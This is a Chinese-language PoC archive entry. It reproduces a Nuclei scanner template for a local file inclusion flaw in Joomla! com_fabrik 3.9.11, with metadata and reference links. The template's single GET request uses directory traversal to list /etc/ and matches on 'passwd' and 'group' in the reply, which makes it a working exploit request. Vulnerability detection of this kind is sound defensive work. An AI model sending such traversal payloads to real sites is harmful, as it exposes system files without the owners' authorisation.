---
title: 'joomla-com-fabrik-lfi: Joomla! com_fabrik 3.9.11 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla! com_fabrik
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-com-fabrik-lfi.yaml
biupoc_url: https://poc.biu.life/ti/LcKVyrrgkXvZKWIz_yKCpz5hi9Gh3t2r3N3wfH_0tLtxnYM2ROY2xI5NwicOkW4G2NYaDmsmRCFChcWaCcYiyY1wuPR2NeUf_3wpDpaR-DNGgEbuUKY
references:
- https://www.exploit-db.com/exploits/48263
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_com_fabrik_lfi/
- https://s4e.io/tools/joomla-com-fabrik-local-file-inclusion
- https://privdayz.com/exploits/joomla-com_fabrik-3-9-11-directory-traversal/
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Joomla/Joomla%21%20com_fabrik%203.9.11%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E/
- https://www.exploit-db.com/exploits/12087
- https://vulmon.com/exploitdetails?qidtp=packetstorm_exploits&qid=cee583e8df398e9f206f9451d94be1bd
---

# joomla-com-fabrik-lfi: Joomla! com_fabrik 3.9.11 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LcKVyrrgkXvZKWIz_yKCpz5hi9Gh3t2r3N3wfH_0tLtxnYM2ROY2xI5NwicOkW4G2NYaDmsmRCFChcWaCcYiyY1wuPR2NeUf_3wpDpaR-DNGgEbuUKY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla! com_fabrik
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla! com_fabrik 3.9.11 is vulnerable to local file inclusion.

## PoC

```yaml
id: joomla-com-fabrik-lfi

info:
  name: Joomla! com_fabrik 3.9.11 - Local File Inclusion
  author: dhiyaneshDk
  severity: high
  description: Joomla! com_fabrik 3.9.11 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/48263
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: joomla,lfi,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/index.php?option=com_fabrik&task=plugin.pluginAjax&plugin=image&g=element&method=onAjax_files&folder=../../../../../../../../../../../../../../../etc/'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"value":"passwd"'
          - '"value":"group"'
          - '"disable":false'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008e6ca463a90ec4ab45b056c6a0b7cfcfdf3412b22eac0b9395b8493b44c71cf5022100af03c40320954112df4c6f36c52aa65f9f05ca70a802d8d459f36bd42dbf333c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-com-fabrik-lfi-joomla-com-fabrik-3-9-11-local-file-inclusion.yaml`](../../pocs/2025/2025_joomla-com-fabrik-lfi-joomla-com-fabrik-3-9-11-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-com-fabrik-lfi.yaml
- https://www.exploit-db.com/exploits/48263
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_com_fabrik_lfi/
- https://s4e.io/tools/joomla-com-fabrik-local-file-inclusion
- https://privdayz.com/exploits/joomla-com_fabrik-3-9-11-directory-traversal/
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Joomla/Joomla%21%20com_fabrik%203.9.11%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E/
- https://www.exploit-db.com/exploits/12087
- https://vulmon.com/exploitdetails?qidtp=packetstorm_exploits&qid=cee583e8df398e9f206f9451d94be1bd
